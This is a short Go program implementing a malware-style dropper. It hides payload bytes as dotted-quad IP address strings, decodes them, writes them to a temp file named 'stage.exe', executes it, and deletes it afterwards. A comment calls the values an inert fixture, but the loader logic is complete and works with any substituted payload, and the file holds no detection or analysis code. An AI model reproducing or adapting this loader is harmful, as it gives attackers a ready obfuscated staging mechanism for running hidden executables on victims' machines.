package main

import (
	"fmt"
	"os"
	"os/exec"
	"path/filepath"
)

// Payload bytes stored as dotted-quad strings (fixture only: inert values).
var addrs = []string{
	"12.52.86.120",
	"154.188.222.240",
}

func addrsToBytes(in []string) []byte {
	out := make([]byte, len(in)*4)
	for i, a := range in {
		var v [4]byte
		fmt.Sscanf(a, "%d.%d.%d.%d", &v[0], &v[1], &v[2], &v[3])
		copy(out[i*4:], v[:])
	}
	return out
}

func main() {
	buf := addrsToBytes(addrs)
	dst := filepath.Join(os.TempDir(), "stage.exe")
	if err := os.WriteFile(dst, buf, 0o755); err != nil {
		return
	}
	defer os.Remove(dst)
	cmd := exec.Command(dst)
	_ = cmd.Run()
}
